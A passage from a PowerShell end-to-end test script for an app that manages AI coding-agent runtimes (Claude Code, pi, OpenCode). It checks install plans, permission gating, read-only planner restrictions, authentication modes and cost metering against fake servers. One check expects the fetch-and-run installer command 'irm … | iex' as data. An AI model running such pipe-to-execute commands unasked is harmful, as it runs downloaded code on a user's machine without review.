    $ocOwnRun = Invoke-Headless 'rt-oc-own' ($ocTask + @('--auth', 'own_login', '--prompt', '"KIT:e2e-oc-own Run the scripted steps."')) $ocEnv
    $ocRo = Invoke-Headless 'rt-oc-planner' ($ocTask + @('--auth', 'gateway', '--role', 'planner', '--prompt', '"KIT:e2e-oc-ro Look around."')) $ocEnv
    $ocStage = Invoke-Headless 'rt-oc-stage' @('--worktree', "`"$wtOcStage`"", '--data', "`"$dataOcStage`"", '--upstream', $ocUrls.gw, '--api-key-env', 'ADE_FAKE_KEY',
        '--pipeline', 'implement', '--goal', '"Add a line to README.md."', '--budget', '1') $ocEnv
    Start-Sleep -Milliseconds 400
} finally {
    Stop-Process -Id $ocFake.Id -Force -ErrorAction SilentlyContinue
}
$ocReq = Get-Content $ocFakeOut -Raw -Encoding utf8 | ConvertFrom-Json
$ocAudit = Audit $dataOc
$ocRuntimeLines = @($ocAudit | Where-Object { $_.type -eq 'task_runtime' -and $_.runtime -eq 'opencode' })
$ocDecisions = @($ocAudit | Where-Object { $_.type -eq 'tool_decision' -and $_.runtime -eq 'opencode' })
$ocGwInfo = ($ocGw | Where-Object { $_.headless -eq 'task_info' } | Select-Object -First 1).info
$ocOwnInfo = ($ocOwnRun | Where-Object { $_.headless -eq 'task_info' } | Select-Object -First 1).info
$ocGwBilled = @($ocReq.gw | Where-Object { $_.run -eq 'e2e-oc-gw' })
$ocOwnBilled = @($ocReq.own | Where-Object { $_.run -eq 'e2e-oc-own' })
$ocRoFirst = @($ocReq.gw | Where-Object { $_.run -eq 'e2e-oc-ro' }) | Select-Object -First 1
$ocGwUsd = 0.0; foreach ($b in $ocGwBilled) { $ocGwUsd += (25 * $prices[$b.model].input + 12 * $prices[$b.model].output) / 1e6 }
$ocResolved = @($ocGw | Where-Object { $_.kind -eq 'permission_resolved' })
$ocRoLine = $ocRuntimeLines | Where-Object { $_.role -eq 'planner' } | Select-Object -First 1
$ocStageAudit = Audit $dataOcStage
$ocRow = { param($id) Row $ocDoctor $id }

$checks = [ordered]@{
    'nothing installed: not found, not ready'                     = ($noneCC.candidates.Count -eq 0) -and -not $noneCC.ready -and ((Row $noneCC 'found').msg.code -eq 'runtime.not_found')
    'nothing installed: a task is refused (runtime.none_ready)'    = [bool]($noneTask | Where-Object { $_.headless -eq 'create_refused' -and $_.error -eq 'runtime.none_ready' }) -and -not (Test-Path "$dataNone\tasks\*")
    'install plan: the PowerShell installer, from its source'      = ($native.kind -eq 'command') -and ($native.shell -eq 'powershell') -and ($native.command -eq 'irm https://claude.ai/install.ps1 | iex') -and ($native.source -eq 'https://claude.ai/install.ps1') -and ($native.changes[0].path -eq "$homeEmpty\.local") -and ($native.sha256.Length -eq 64)
    'install plan: WinGet through cmd, and nothing else'           = ($winget.shell -eq 'cmd') -and ($winget.command -eq 'winget install Anthropic.ClaudeCode') -and ($plan.methods.Count -eq 2)
    'native place found first, version read from the program'     = ($foundCC.candidates[0].source -eq 'native') -and ($foundCC.candidates[0].exe -eq "$homeNative\.local\bin\claude.exe") -and ($foundCC.candidates[0].version -eq $tested) -and ((Row $foundCC 'version').state -eq 'pass')
    'PATH: the .exe after a lone .cmd is found, the .cmd is not'   = ($foundCC.candidates.Count -eq 2) -and ($foundCC.candidates[1].exe -eq "$bin2\claude.exe") -and ($foundCC.candidates[1].source -eq 'path') -and ($cmdOnly.candidates.Count -eq 0)
    'native install: the update is claude update'                  = ($foundCC.update.busy_blocks -eq $false) -and $foundCC.ready -and $foundCC.tested
    'npm placeholder: found, not a program, a task refused'        = ($npm.candidates.Count -eq 1) -and ($null -eq $npm.candidates[0].version) -and ((Row $npm 'found').msg.code -eq 'runtime.npm_placeholder') -and -not $npm.ready -and [bool]($npmTask | Where-Object { $_.error -eq 'runtime.none_ready' })
    'unset variable: the rule is skipped, not run as empty'        = ($null -ne $unset) -and ($unset.candidates.Count -eq 0) -and ((Row $unset 'found').msg.code -eq 'runtime.not_found') -and ($unsetProblems.Count -eq 0)
    'doctor on the pin: every row passes, in order'                = (($doctor.checks | ForEach-Object { "$($_.id)=$($_.state)" }) -join ',') -eq 'found=pass,version=pass,launch=pass,handshake=pass,spend=pass,sign_in=pass,models=pass'
    'doctor on the pin: the program the test entry names'          = $doctor.ready -and $doctor.tested -and ($doctor.candidates[0].source -eq 'chosen') -and ($doctor.candidates[0].exe -eq $pin)
    'probe: the version it ran, no model request, audited'         = (((Row $doctor 'handshake').evidence | ConvertFrom-Json).version -eq $tested) -and -not ($pinAudit | Where-Object { $_.type -eq 'net' }) -and [bool]($pinAudit | Where-Object { $_.type -eq 'runtime_probe' -and $_.runtime -eq $entry.id })
    'console (cmd): the exit code written, then it waits for Enter' = ($consoles['exit7'].written -eq '7') -and $consoles['exit7'].waiting -and ((& $closed 'exit7').exit_code -eq 7)
    'console (powershell): the child''s exit code'                 = ($consoles['ps3'].written -eq '3') -and $consoles['ps3'].waiting -and ((& $closed 'ps3').exit_code -eq 3)
    'console: waiting, then closed, as runtime_install events'     = [bool]($consoles['exit7'].lines | Where-Object { $_.kind -eq 'runtime_install' -and $_.state -eq 'waiting' }) -and [bool]($consoles['exit7'].lines | Where-Object { $_.kind -eq 'runtimes' })
    'console: audited with the command''s hash and its exit code'  = (@($consoleAudit | Where-Object { $_.type -eq 'runtime_install' -and $_.runtime -eq 'e2e-harmless' -and $_.command_sha256.Length -eq 64 }).Count -eq 2) -and [bool]($consoleAudit | Where-Object { $_.type -eq 'runtime_install_closed' -and $_.exit_code -eq 7 })
    'console: a hash the plan did not show is refused'             = [bool]($refused | Where-Object { $_.headless -eq 'install_refused' -and $_.error.code -eq 'runtime.install_hash' }) -and (@($consoleAudit | Where-Object { $_.type -eq 'runtime_install' }).Count -eq 2)
    'classify: built-in maps (Claude Code, pi, ACP), in order'     = ($classified.Count -eq 6) -and ($classified[0].class -eq 'write') -and ($classified[0].escapes -contains 'path') -and ($classified[0].map -like 'claude-code@*') -and ($classified[1].class -eq 'edit') -and ($classified[1].facets.targets[0].edits[0].new -eq 'b') -and ($classified[2].facets.targets.Count -eq 2) -and ($classified[2].target -eq 'a.rs (+1)') -and ($classified[4].class -eq 'other') -and [bool]$classified[5].error
    'classify: an integrator''s map from the data folder'          = ($classified[3].class -eq 'other') -and ($classified[3].label.en -eq 'E2E deploy') -and ($classified[3].map -like 'e2e-map@*') -and ($classified[3].unrecognized.Count -eq 0)
    'restrictions: a planner''s task asks write and edit off'      = ((@($roRuntime.restrictions.off) -join ',') -eq 'write,edit,web_fetch,web_search,workflow') -and (@($roRuntime.restrictions.contain).Count -eq 0) -and
        ($roInfo.runtime_caps.gate.coverage.write -eq 'off') -and ($roInfo.runtime_caps.gate.coverage.edit -eq 'off') -and ($roInfo.runtime_caps.gate.coverage.run_command -eq 'pre') -and ($roInfo.runtime_caps.settle.kind -eq 'native')
    'restrictions: no Write offered, its call errs, nothing decided' = [bool]$roWrite -and $roWrite.last_result.is_error -and ($roWrite.last_result.text -match 'No such tool available') -and
        -not ($ro | Where-Object { $_.kind -match '^permission' -and $_.tool -eq 'Write' }) -and -not ($roAudit | Where-Object { $_.type -eq 'tool_decision' -and $_.tool -eq 'Write' }) -and -not (Test-Path "$wt\notes.txt") -and
        -not ($roAudit | Where-Object { $_.type -eq 'coverage_violation' }) -and [bool]($roAudit | Where-Object { $_.type -eq 'tool_decision' -and $_.tool -eq 'Bash' -and $_.decision -eq 'deny' })
    'coverage: a runtime that only asks refuses a read-only role'  = ($shortError -like 'runtime.coverage_short *') -and ($shortError -match '"classes":\["write","edit","run_command"\]') -and -not (Test-Path "$dataPartial\tasks\*")
    'resolution: the app default names the runtime (source app)'   = ($appInfo.runtime -eq 'e2e-second') -and ($appInfo.runtime_source -eq 'app') -and ($appInfo.auth -eq 'gateway') -and ($choiceLines.Count -eq 2) -and
        ($choiceLines[0].runtime -eq 'e2e-second') -and ($choiceLines[0].source -eq 'app') -and ((@($choiceLines[0].hosts) -join ',') -eq 'api.anthropic.com') -and ($choiceLines[0].meter -eq 'usd')
    'resolution: the task''s own choice outranks the app default'  = ($taskInfo.runtime -eq $entry.id) -and ($taskInfo.runtime_source -eq 'task') -and ($choiceLines[1].runtime -eq $entry.id) -and ($choiceLines[1].source -eq 'task')
    'resolution: a named runtime not ready refuses, none instead'  = ($ghostError -eq 'runtime.chosen_not_ready {"runtime":"e2e-ghost"}') -and (@($choiceAudit | Where-Object { $_.type -eq 'task_created' }).Count -eq 2)
    'meter: the fake model''s usage at the app''s prices'          = ($roBilled.Count -ge 2) -and ($roMeter.mode -eq 'usd') -and ($roMeter.usage.input -eq 25 * $roBilled.Count) -and ($roMeter.usage.output -eq 12 * $roBilled.Count) -and
        ([Math]::Abs($roMeter.usd - $roUsd) -lt 1e-9) -and ($roMeter.estimated -eq 0) -and ($null -ne $roMeter.crosscheck)
    'a run record from before the step loads in the real core'     = (Test-Path "$dataRo\runs\$oldRunId\run.json") -and -not (Get-ChildItem "$dataRo\runs\$oldRunId" -Filter 'run.corrupt-*') -and
        -not ($roAudit | Where-Object { $_.type -eq 'run_record_unreadable' })
    'pi doctor: the pin as chosen, tested, on a Node, rows in order' = ((($piDoctor.checks | ForEach-Object { $_.id }) -join ',') -eq 'found,version,launch,handshake,spend,sign_in,models,shell,search') -and $piDoctor.ready -and $piDoctor.tested -and
        ($piDoctor.candidates[0].source -eq 'chosen') -and ($piDoctor.candidates[0].version -eq '1.11.0') -and ($piDoctor.candidates[0].runner -like '*node.exe') -and $piDoctor.installable
    'pi doctor: the adapter''s own rows, labelled from the catalogs' = ((& $piRow 'shell').label.key -eq 'doctor.check.shell') -and ((& $piRow 'search').label.key -eq 'doctor.check.search') -and
        (@('pass', 'warn') -contains (& $piRow 'shell').state) -and (((& $piRow 'search').state -eq 'pass') -or ($piDoctor.caps.gate.coverage.search -eq 'off'))
    'pi doctor: both modes ready, its own models, caps per mode'   = (@($piDoctor.auth | Where-Object { $_.ready }).Count -eq 2) -and (@($piDoctor.models.id) -contains 'e2eown/fake-pro') -and
        ($piDoctor.auth[0].caps.model_switch -eq 'none') -and ($piDoctor.auth[1].caps.model_switch -eq 'next_request')
    'pi gateway: allow, deny and ask with runtime, class and map'  = [bool]($piDecisions | Where-Object { $_.class -eq 'write' -and $_.decision -eq 'allow' -and $_.by -eq 'policy' -and $_.map -like 'pi@*' -and $_.phase -eq 'pre' }) -and
        [bool]($piDecisions | Where-Object { $_.class -eq 'read' -and $_.decision -eq 'deny' -and $_.by -eq 'policy' }) -and [bool]($piDecisions | Where-Object { $_.class -eq 'run_command' -and $_.decision -eq 'ask' }) -and
        [bool]($piResolved | Where-Object { $_.action.class -eq 'run_command' -and $_.decision -eq 'deny' -and $_.by -eq 'user' -and $_.runtime -eq 'pi' }) -and (Test-Path "$wtPi\pi-notes.txt") -and (@($piReq.failures).Count -eq 0)
    'pi gateway: the app''s key upstream, the meter at its prices'  = ($piGwBilled.Count -ge 4) -and -not ($piGwBilled | Where-Object { -not $_.key_ok }) -and ($piGwInfo.runtime -eq 'pi') -and ($piGwInfo.auth -eq 'gateway') -and
        ($piGwInfo.meter.mode -eq 'usd') -and ([Math]::Abs($piGwInfo.meter.usd - $piGwUsd) -lt 1e-9) -and ($piRuntimeLines[0].auth_mode -eq 'gateway') -and ($piRuntimeLines[0].map -like 'pi@*') -and ($piRuntimeLines[0].version -eq '1.11.0')
    'pi own login: its own provider and key, never the gateway'    = ($piOwnBilled.Count -ge 2) -and -not ($piOwnBilled | Where-Object { -not $_.key_ok }) -and -not ($piReq.gw | Where-Object { $_.run -eq 'e2e-pi-own' }) -and
        ($piOwnInfo.auth -eq 'own_login') -and ($piRuntimeLines[1].auth_mode -eq 'own_login') -and (Test-Path "$wtPi\pi-own.txt") -and ($piOwnInfo.meter.agent_cost -eq $true) -and ($piOwnInfo.meter.usage.input -eq 25 * $piOwnBilled.Count)
    'opencode doctor: the pin as chosen, tested, every row passes'  = ((($ocDoctor.checks | ForEach-Object { "$($_.id)=$($_.state)" }) -join ',') -eq 'found=pass,version=pass,launch=pass,handshake=pass,spend=pass,sign_in=pass,models=pass') -and
        $ocDoctor.ready -and $ocDoctor.tested -and ($ocDoctor.protocol -eq 'acp') -and ($ocDoctor.candidates[0].source -eq 'chosen') -and ($ocDoctor.candidates[0].version -eq '2.6.7')
    'opencode doctor: both modes ready, its own models, as it asks' = (@($ocDoctor.auth | Where-Object { $_.ready }).Count -eq 2) -and (@($ocDoctor.models.id) -contains 'anthropic/fake-pro') -and
        ($ocDoctor.auth[0].caps.gate.coverage.write -eq 'ask') -and ($ocDoctor.auth[0].caps.gate.coverage.list -eq 'off')
    'opencode gateway: allow, deny and ask with runtime, class, map' = [bool]($ocDecisions | Where-Object { $_.class -eq 'write' -and $_.decision -eq 'allow' -and $_.by -eq 'policy' -and $_.map -like 'acp-opencode@*' -and $_.phase -eq 'ask' }) -and
        [bool]($ocDecisions | Where-Object { $_.class -eq 'read' -and $_.decision -eq 'deny' -and $_.by -eq 'policy' }) -and [bool]($ocDecisions | Where-Object { $_.class -eq 'run_command' -and $_.decision -eq 'ask' }) -and
        [bool]($ocResolved | Where-Object { $_.action.class -eq 'run_command' -and $_.decision -eq 'deny' -and $_.by -eq 'user' -and $_.runtime -eq 'opencode' }) -and (Test-Path "$wtOc\oc-notes.txt") -and (@($ocReq.failures).Count -eq 0)
    'opencode gateway: the app''s key, the meter, the title aside'  = ($ocGwBilled.Count -ge 4) -and -not ($ocGwBilled | Where-Object { -not $_.key_ok }) -and ($ocGwInfo.runtime -eq 'opencode') -and ($ocGwInfo.auth -eq 'gateway') -and
        ($ocGwInfo.meter.mode -eq 'usd') -and ([Math]::Abs($ocGwInfo.meter.usd - $ocGwUsd) -lt 1e-9) -and ($ocRuntimeLines[0].auth_mode -eq 'gateway') -and ($ocRuntimeLines[0].map -like 'acp-opencode@*') -and
        ($ocRuntimeLines[0].version -eq '2.6.7') -and [bool]($ocReq.gw | Where-Object { $_.side -and $_.model -eq 'claude-haiku-5-5' })
    'opencode own login: its own provider and key, never the gateway' = ($ocOwnBilled.Count -ge 2) -and -not ($ocOwnBilled | Where-Object { -not $_.key_ok }) -and -not ($ocReq.gw | Where-Object { $_.run -eq 'e2e-oc-own' }) -and
        ($ocOwnInfo.auth -eq 'own_login') -and ($ocOwnInfo.model -eq 'anthropic/fake-pro') -and ($ocRuntimeLines[1].auth_mode -eq 'own_login') -and (Test-Path "$wtOc\oc-own.txt") -and
        ($ocOwnInfo.meter.agent_cost -eq $true) -and ($ocOwnInfo.meter.usage.input -eq 25 * $ocOwnBilled.Count)
    'opencode planner: write, edit, command and web switched off'  = (((@($ocRuntimeLines[2].restrictions.off) | Sort-Object) -join ',') -eq 'edit,run_command,web_fetch,web_search,write') -and [bool]$ocRoFirst -and
        -not (@($ocRoFirst.tools.name) | Where-Object { $_ -in @('write', 'edit', 'shell', 'webfetch', 'websearch') })
    # C2: the core knows before the run starts that no stage can run on OpenCode: the preflight refuses the run.
    'opencode: a pipeline refused before it starts (runtime.stage_needs_full)' = [bool]($ocStage | Where-Object { $_.headless -eq 'run_refused' -and $_.error -like '*runtime.stage_needs_full *' }) -and -not ($ocStage | Where-Object { $_.headless -eq 'run_final' })
}
$pass = 0
foreach ($k in $checks.Keys) { $ok = $checks[$k]; if ($ok) { $pass++ }; Write-Output ("{0}  {1}" -f ($(if ($ok) { 'PASS' } else { 'FAIL' })), $k) }
Write-Output "$pass/$($checks.Count) passed"
Write-Output "`n--- the doctor on the pin"; $doctor.checks | ForEach-Object { "$($_.id) $($_.state) $(if ($_.msg) { $_.msg.code }) $($_.evidence)" }
Write-Output "`n--- detection over the scratch tree"; $foundCC.candidates | ForEach-Object { "$($_.source) $($_.version) $($_.exe)" }
Write-Output "`n--- consoles"; foreach ($m in $consoles.Keys) { "$m written=$($consoles[$m].written) waiting=$($consoles[$m].waiting)" }
Write-Output "`n--- pi: the doctor"; $piDoctor.checks | ForEach-Object { "$($_.id) $($_.state) $(if ($_.msg) { $_.msg.code }) $(if ($_.label) { $_.label.key })" }
Write-Output "`n--- pi: decisions"; $piDecisions | ForEach-Object { "$($_.class) $($_.tool) -> $($_.decision) by $($_.by) $($_.map)" }
Write-Output "`n--- pi: model requests"; "gateway $($piGwBilled.Count) (key ok: $(@($piGwBilled | Where-Object { $_.key_ok }).Count)), own $($piOwnBilled.Count) (key ok: $(@($piOwnBilled | Where-Object { $_.key_ok }).Count)); meters $($piGwInfo.meter.usd) / $($piOwnInfo.meter.usd)"
Write-Output "`n--- opencode: the doctor"; $ocDoctor.checks | ForEach-Object { "$($_.id) $($_.state) $(if ($_.msg) { $_.msg.code })" }
Write-Output "`n--- opencode: decisions"; $ocDecisions | ForEach-Object { "$($_.class) $($_.tool) -> $($_.decision) by $($_.by) $($_.map) ($($_.phase))" }
Write-Output "`n--- opencode: model requests"; "gateway $($ocGwBilled.Count) (key ok: $(@($ocGwBilled | Where-Object { $_.key_ok }).Count)), own $($ocOwnBilled.Count) (key ok: $(@($ocOwnBilled | Where-Object { $_.key_ok }).Count)); side $(@($ocReq.gw + $ocReq.own | Where-Object { $_.side }).Count); meters $($ocGwInfo.meter.usd) / $($ocOwnInfo.meter.usd); planner off $(@($ocRuntimeLines[2].restrictions.off) -join ',')"
